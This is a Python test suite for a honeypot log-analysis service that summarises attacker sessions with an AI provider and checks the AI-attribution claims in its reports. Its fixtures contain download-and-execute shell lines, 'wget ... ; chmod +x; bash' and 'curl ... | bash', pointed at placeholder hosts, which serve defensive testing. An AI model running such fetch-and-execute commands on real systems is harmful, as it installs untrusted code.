from datetime import datetime
import json
from pathlib import Path
import tempfile
from types import SimpleNamespace
import unittest
from unittest.mock import MagicMock, patch

from log_ai import (AI_LIMIT, LogAssessment, LogReports, collect_logs,
                    command_tools, prepare, validate)


def records(command='wget https://example.invalid/test; chmod +x /tmp/test; bash /tmp/test'):
    return [dict(evidence_id='C1', record_id=1, kind='command', timestamp=datetime(2026, 12, 8, 12),
                 session='session-one', src_ip='192.0.2.10', input=command),
            dict(evidence_id='A1', record_id=1, kind='authentication', timestamp=datetime(2026, 12, 8, 11, 59),
                 session='session-one', src_ip='192.0.2.10', success=0),
            dict(evidence_id='D1', record_id=1, kind='download', timestamp=datetime(2026, 12, 8, 12, 1),
                 session='session-one', src_ip='192.0.2.10', url='https://example.invalid/test', shasum='a' * 64)]


def assessment(ai_status='No specific AI indicators', ai_ids=None):
    return LogAssessment(
        summary='An observed session attempted file retrieval and shell execution.',
        threat_level='Medium', likely_objective='Possible payload delivery; success is not established.',
        findings=[dict(stage='Payload delivery', severity='Medium', observation='wget was invoked.',
                       interpretation='May attempt to retrieve a payload.', evidence_ids=['C1', 'D1'])],
        ai_assistance=dict(assessment=ai_status, rationale='No direct evidence of AI authorship.',
                           evidence_ids=ai_ids or [], alternative_explanations=['Human or conventional script'],
                           additional_telemetry_needed=['Attacker-side process and API telemetry']),
        automation=dict(assessment='Possible automation', rationale='Chaining is compatible with a script.', evidence_ids=['C1']),
        mitigation_plans=[dict(tool_id='wazuh', priority='Near term', reason='Attempted file changes.',
                               recommended_action='Monitor production endpoint file changes.',
                               limitations='Requires a deployed and configured agent.', evidence_ids=['C1'])],
        next_steps=['Correlate the captured file with its session.'], limitations=['Bounded evidence window.'])


class EvidenceTests(unittest.TestCase):
    def test_tools_from_command_position_not_echoed_names(self):
        self.assertEqual(command_tools('echo "hydra nmap openai"; /usr/bin/curl https://example.invalid | bash'), ['bash', 'curl'])
        self.assertEqual(command_tools('uname -a; whoami; chmod +x /tmp/file'), ['chmod', 'uname', 'whoami'])
        self.assertEqual(command_tools('printf "unterminated'), [])

    def test_no_ai_attribution_from_ordinary_automation(self):
        payload = prepare(records())
        self.assertEqual(payload['ai_reference_ids'], [])
        self.assertEqual({tool['name'] for tool in payload['observed_tools']}, {'wget', 'chmod', 'bash'})
        with self.assertRaisesRegex(ValueError, 'explicit AI references'):
            validate(assessment('Possible AI-related indicators', ['C1']), payload)

    def test_echoed_ai_brand_is_not_an_ai_client_indicator(self):
        self.assertEqual(prepare(records('echo "openai claude ollama"'))['ai_reference_ids'], [])

    def test_explicit_ai_reference_is_possible_not_confirmed(self):
        payload = prepare(records('ollama run example-model'))
        report = assessment('Possible AI-related indicators', ['C1'])
        validate(report, payload)
        self.assertIn(AI_LIMIT, report.limitations)
        self.assertEqual(payload['ai_reference_ids'], ['C1'])

    def test_unknown_evidence_is_rejected(self):
        report = assessment()
        report.findings[0].evidence_ids = ['C999']
        with self.assertRaisesRegex(ValueError, 'unsupported evidence'):
            validate(report, prepare(records()))

    def test_ai_caveats_have_useful_fallbacks(self):
        report = assessment()
        report.ai_assistance.alternative_explanations = []
        report.ai_assistance.additional_telemetry_needed = []
        validate(report, prepare(records()))
        self.assertTrue(report.ai_assistance.alternative_explanations)
        self.assertTrue(report.ai_assistance.additional_telemetry_needed)

    def test_input_is_bounded_and_timestamps_are_preserved(self):
        data = records('x' * 1000000)
        payload = prepare(data)
        self.assertTrue(payload['scope']['input_truncated'])
        self.assertLess(len(json.dumps(payload)), 50000)
        self.assertEqual(payload['scope']['first_event'], '2026-12-08 11:59:00')
        self.assertEqual(payload['scope']['counts']['authentication'], 1)

    def test_queries_include_actual_event_times_and_exclude_passwords(self):
        connection = MagicMock()
        cursor = connection.cursor.return_value
        cursor.fetchall.return_value = []
        self.assertEqual(collect_logs(connection), [])
        queries = '\n'.join(call.args[0] for call in cursor.execute.call_args_list)
        self.assertIn('i.timestamp', queries)
        self.assertIn('FROM auth', queries)
        self.assertNotIn('password', queries.lower())
        cursor.close.assert_called_once()


class LogReportTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.service = LogReports(Path(self.temp.name))
        self.client = MagicMock()
        self.client.responses.parse.return_value = SimpleNamespace(status='completed', output_parsed=assessment())
        self.factory = MagicMock()
        self.factory.return_value.__enter__.return_value = self.client

    def test_saved_report_reused_without_new_charge(self):
        saved, cached = self.service.generate(records(), 'test-key', self.factory)
        self.assertFalse(cached)
        reused, cached = self.service.generate(records(), None, self.factory)
        self.assertTrue(cached)
        self.assertEqual(saved, reused)
        self.client.responses.parse.assert_called_once()
        self.assertEqual(self.service.latest(), saved)
        self.assertFalse(self.client.responses.parse.call_args.kwargs['store'])

    def test_changed_evidence_invalidates_cache(self):
        self.service.generate(records(), 'test-key', self.factory)
        self.service.generate(records('whoami'), 'test-key', self.factory)
        self.assertEqual(self.client.responses.parse.call_count, 2)

    def test_empty_data_and_missing_key_do_not_call_provider(self):
        with self.assertRaises(ValueError):
            self.service.generate([], 'test-key', self.factory)
        with self.assertRaises(RuntimeError):
            self.service.generate(records(), None, self.factory)
        self.factory.assert_not_called()

    def test_incomplete_response_is_not_saved(self):
        self.client.responses.parse.return_value = SimpleNamespace(status='incomplete', output_parsed=None)
        with self.assertRaises(ValueError):
            self.service.generate(records(), 'test-key', self.factory)
        self.assertIsNone(self.service.latest())


class LogRouteTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        with patch('docker.from_env'):
            import app
        cls.module = app

    def test_get_never_queries_database_or_generates(self):
        with patch.object(self.module, 'get_db') as database, patch.object(self.module, 'log_reports') as service:
            service.latest.return_value = None
            response = self.module.app.test_client().get('/api/ai_summary')
            self.assertEqual(response.status_code, 200)
            self.assertIsNone(response.json['report'])
            database.assert_not_called()
            service.generate.assert_not_called()

    def test_post_collects_data_and_closes_connection(self):
        with patch.object(self.module, 'get_db') as database, patch.object(self.module, 'collect_logs', return_value=records()), patch.object(self.module, 'log_reports') as service:
            service.generate.return_value = ({'report_id': 'fixture'}, True)
            response = self.module.app.test_client().post('/api/ai_summary')
            self.assertEqual(response.status_code, 200)
            self.assertTrue(response.json['cached'])
            database.return_value.close.assert_called_once()

    def test_provider_errors_do_not_expose_secrets(self):
        with patch.object(self.module, 'get_db', side_effect=Exception('sensitive detail')):
            response = self.module.app.test_client().post('/api/ai_summary')
            self.assertEqual(response.status_code, 502)
            self.assertNotIn('sensitive detail', response.text)
